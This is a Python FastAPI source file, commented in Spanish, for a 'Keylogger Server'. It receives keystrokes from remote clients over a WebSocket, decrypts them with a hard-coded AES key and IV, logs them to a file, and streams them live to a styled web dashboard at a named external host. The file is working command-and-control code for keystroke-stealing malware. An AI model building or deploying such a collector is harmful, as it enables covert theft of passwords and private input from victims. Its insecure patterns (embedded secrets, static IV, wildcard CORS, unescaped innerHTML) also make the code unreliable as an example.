from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.middleware.cors import CORSMiddleware
from fastapi.staticfiles import StaticFiles
from fastapi.responses import HTMLResponse
import json
import logging
from datetime import datetime
import base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import padding
import os

# Configurar logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

app = FastAPI(title="Keylogger Server", version="1.0.0")

# Configurar CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Clave de cifrado AES (32 bytes para AES-256)
# En producción, esta clave debería estar en variables de entorno
ENCRYPTION_KEY = base64.b64decode('TKRfQjMeq47PPQEwr+MQ/18G1FxGaWf4K3ZxQkOqNbc=')
IV = base64.b64decode('4OVtH1B2lvR3svYaB0w+hg==')

def encrypt_data(data: str) -> str:
    """Cifra datos usando AES-256-CBC"""
    try:
        # Crear cipher
        cipher = Cipher(algorithms.AES(ENCRYPTION_KEY), modes.CBC(IV), backend=default_backend())
        encryptor = cipher.encryptor()
        
        # Aplicar padding
        padder = padding.PKCS7(128).padder()
        padded_data = padder.update(data.encode('utf-8')) + padder.finalize()
        
        # Cifrar
        encrypted_data = encryptor.update(padded_data) + encryptor.finalize()
        
        # Codificar en base64
        return base64.b64encode(encrypted_data).decode('utf-8')
    except Exception as e:
        logger.error(f"Error cifrando datos: {e}")
        return data

def decrypt_data(encrypted_data: str) -> str:
    """Descifra datos usando AES-256-CBC"""
    try:
        # Decodificar base64
        encrypted_bytes = base64.b64decode(encrypted_data.encode('utf-8'))
        
        # Crear cipher
        cipher = Cipher(algorithms.AES(ENCRYPTION_KEY), modes.CBC(IV), backend=default_backend())
        decryptor = cipher.decryptor()
        
        # Descifrar
        decrypted_padded = decryptor.update(encrypted_bytes) + decryptor.finalize()
        
        # Remover padding
        unpadder = padding.PKCS7(128).unpadder()
        decrypted_data = unpadder.update(decrypted_padded) + unpadder.finalize()
        
        return decrypted_data.decode('utf-8')
    except Exception as e:
        logger.error(f"Error descifrando datos: {e}")
        return encrypted_data

# Almacenar conexiones WebSocket activas
active_connections = []

@app.get("/", response_class=HTMLResponse)
async def root():
    return """
    <!DOCTYPE html>
    <html lang="es">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Keylogger - Monitor en Tiempo Real</title>
        <style>
            body {
                font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
                margin: 0;
                padding: 20px;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                min-height: 100vh;
            }
            .container {
                max-width: 1200px;
                margin: 0 auto;
                background: white;
                border-radius: 15px;
                box-shadow: 0 20px 40px rgba(0,0,0,0.1);
                overflow: hidden;
            }
            .header {
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                color: white;
                padding: 20px;
                text-align: center;
            }
            .header h1 {
                margin: 0;
                font-size: 2.5em;
                font-weight: 300;
            }
            .status {
                display: flex;
                justify-content: space-between;
                align-items: center;
                padding: 15px 20px;
                background: #f8f9fa;
                border-bottom: 1px solid #e9ecef;
            }
            .status-indicator {
                display: flex;
                align-items: center;
                gap: 10px;
            }
            .status-dot {
                width: 12px;
                height: 12px;
                border-radius: 50%;
                background: #dc3545;
                animation: pulse 2s infinite;
            }
            .status-dot.connected {
                background: #28a745;
            }
            .content {
                padding: 20px;
                max-height: 600px;
                overflow-y: auto;
            }
            .keystroke {
                display: flex;
                justify-content: space-between;
                align-items: center;
                padding: 10px 15px;
                margin: 5px 0;
                background: #f8f9fa;
                border-radius: 8px;
                border-left: 4px solid #667eea;
                transition: all 0.3s ease;
            }
            .keystroke:hover {
                background: #e9ecef;
                transform: translateX(5px);
            }
            .key {
                font-weight: bold;
                color: #667eea;
                font-size: 1.2em;
                min-width: 60px;
            }
            .timestamp {
                color: #6c757d;
                font-size: 0.9em;
            }
            .client-info {
                color: #495057;
                font-size: 0.9em;
            }
            .stats {
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
                gap: 15px;
                margin-bottom: 20px;
            }
            .stat-card {
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                color: white;
                padding: 20px;
                border-radius: 10px;
                text-align: center;
            }
            .stat-number {
                font-size: 2em;
                font-weight: bold;
                margin-bottom: 5px;
            }
            .stat-label {
                font-size: 0.9em;
                opacity: 0.9;
            }
            @keyframes pulse {
                0% { opacity: 1; }
                50% { opacity: 0.5; }
                100% { opacity: 1; }
            }
            .empty-state {
                text-align: center;
                color: #6c757d;
                padding: 40px;
                font-size: 1.1em;
            }
        </style>
    </head>
    <body>
        <div class="container">
            <div class="header">
                <h1>🔍 Keylogger Monitor</h1>
                <p>Monitoreo en tiempo real de teclas capturadas</p>
            </div>
            
            <div class="status">
                <div class="status-indicator">
                    <div class="status-dot" id="statusDot"></div>
                    <span id="statusText">Desconectado</span>
                </div>
                <div>
                    <span id="connectionCount">0</span> conexiones activas
                </div>
            </div>
            
            <div class="content">
                <div class="stats">
                    <div class="stat-card">
                        <div class="stat-number" id="totalKeystrokes">0</div>
                        <div class="stat-label">Total Teclas</div>
                    </div>
                    <div class="stat-card">
                        <div class="stat-number" id="uniqueKeys">0</div>
                        <div class="stat-label">Teclas Únicas</div>
                    </div>
                    <div class="stat-card">
                        <div class="stat-number" id="activeClients">0</div>
                        <div class="stat-label">Clientes Activos</div>
                    </div>
                </div>
                
                <div id="keystrokesContainer">
                    <div class="empty-state">
                        Esperando teclas... Las teclas capturadas aparecerán aquí en tiempo real.
                    </div>
                </div>
            </div>
        </div>

        <script>
            let ws;
            let totalKeystrokes = 0;
            let uniqueKeys = new Set();
            let isConnected = false;

            function connect() {
                ws = new WebSocket('wss://seguridad.arturoalvarez.website/ws');
                
                ws.onopen = function() {
                    isConnected = true;
                    updateStatus(true);
                    console.log('Conectado al servidor WebSocket');
                };
                
                ws.onmessage = function(event) {
                    try {
                        const data = JSON.parse(event.data);
                        if (data.key) {
                            addKeystroke(data);
                            updateStats(data);
                        }
                    } catch (e) {
                        console.error('Error parsing message:', e);
                    }
                };
                
                ws.onclose = function() {
                    isConnected = false;
                    updateStatus(false);
                    console.log('Desconectado del servidor WebSocket');
                    // Reconectar después de 3 segundos
                    setTimeout(connect, 3000);
                };
                
                ws.onerror = function(error) {
                    console.error('Error de WebSocket:', error);
                    isConnected = false;
                    updateStatus(false);
                };
            }

            function updateStatus(connected) {
                const statusDot = document.getElementById('statusDot');
                const statusText = document.getElementById('statusText');
                
                if (connected) {
                    statusDot.classList.add('connected');
                    statusText.textContent = 'Conectado';
                } else {
                    statusDot.classList.remove('connected');
                    statusText.textContent = 'Desconectado';
                }
            }

            function addKeystroke(data) {
                const container = document.getElementById('keystrokesContainer');
                
                // Remover mensaje de estado vacío si existe
                const emptyState = container.querySelector('.empty-state');
                if (emptyState) {
                    emptyState.remove();
                }
                
                const keystrokeDiv = document.createElement('div');
                keystrokeDiv.className = 'keystroke';
                
                const timestamp = new Date(data.timestamp).toLocaleTimeString();
                
                keystrokeDiv.innerHTML = `
                    <div class="key">${data.key}</div>
                    <div class="client-info">Cliente ${data.client_id}</div>
                    <div class="timestamp">${timestamp}</div>
                `;
                
                // Insertar al principio para mostrar las más recientes primero
                container.insertBefore(keystrokeDiv, container.firstChild);
                
                // Limitar a 100 elementos para no sobrecargar la página
                const keystrokes = container.querySelectorAll('.keystroke');
                if (keystrokes.length > 100) {
                    keystrokes[keystrokes.length - 1].remove();
                }
            }

            function updateStats(data) {
                totalKeystrokes++;
                uniqueKeys.add(data.key);
                
                document.getElementById('totalKeystrokes').textContent = totalKeystrokes;
                document.getElementById('uniqueKeys').textContent = uniqueKeys.size;
            }

            // Conectar al cargar la página
            connect();
            
            // Actualizar estadísticas de conexión cada 5 segundos
            setInterval(async () => {
                try {
                    const response = await fetch('/health');
                    const data = await response.json();
                    document.getElementById('connectionCount').textContent = data.connections;
                    document.getElementById('activeClients').textContent = data.connections;
                } catch (e) {
                    console.error('Error fetching health:', e);
                }
            }, 5000);
        </script>
    </body>
    </html>
    """

@app.get("/health")
async def health_check():
    return {"status": "healthy", "connections": len(active_connections)}

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    await websocket.accept()
    active_connections.append(websocket)
    client_id = len(active_connections)
    
    logger.info(f"Cliente {client_id} conectado. Total conexiones: {len(active_connections)}")
    
    try:
        while True:
            # Recibir datos del cliente
            data = await websocket.receive_text()
            original_data = data
            # Intentar descifrar los datos primero
            try:
                logger.info(f"Datos recibidos del cliente {client_id}: {data}")
                decrypted_data = decrypt_data(data)
                logger.info(f"Datos descifrados del cliente {client_id}: {decrypted_data}")
                data = decrypted_data
            except Exception as e:
                logger.info(f"No se pudo descifrar, usando como texto plano. Datos: {original_data}")
            # Parsear el JSON recibido
            try:
                keystroke_data = json.loads(data)
                timestamp = datetime.now().isoformat()
                # Agregar timestamp y client_id
                keystroke_data["timestamp"] = timestamp
                keystroke_data["client_id"] = client_id
                # Log de la tecla recibida
                logger.info(f"Tecla recibida de cliente {client_id}: {keystroke_data}")
                # Guardar en archivo (opcional)
                with open("./logs/keystrokes.log", "a") as f:
                    f.write(f"{json.dumps(keystroke_data)}\n")
                # Enviar confirmación cifrada al cliente que envió la tecla
                confirmation = json.dumps({
                    "status": "received",
                    "message": "Tecla procesada correctamente"
                })
                try:
                    encrypted_confirmation = encrypt_data(confirmation)
                    await websocket.send_text(encrypted_confirmation)
                except Exception as e:
                    logger.error(f"Error cifrando confirmación: {e}")
                    await websocket.send_text(confirmation)
                # Reenviar la tecla a TODOS los clientes conectados (incluyendo la interfaz web) en texto plano
                for connection in active_connections:
                    if connection != websocket:
                        try:
                            await connection.send_text(json.dumps(keystroke_data))
                        except Exception as e:
                            logger.error(f"Error enviando a cliente: {e}")
                            if connection in active_connections:
                                active_connections.remove(connection)
            except json.JSONDecodeError:
                logger.error(f"Error al parsear JSON del cliente {client_id}: {data}")
                error_msg = json.dumps({
                    "status": "error",
                    "message": "Formato JSON inválido"
                })
                try:
                    encrypted_error = encrypt_data(error_msg)
                    await websocket.send_text(encrypted_error)
                except Exception as e:
                    logger.error(f"Error cifrando error: {e}")
                    await websocket.send_text(error_msg)
    except WebSocketDisconnect:
        active_connections.remove(websocket)
        logger.info(f"Cliente {client_id} desconectado. Total conexiones: {len(active_connections)}")

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
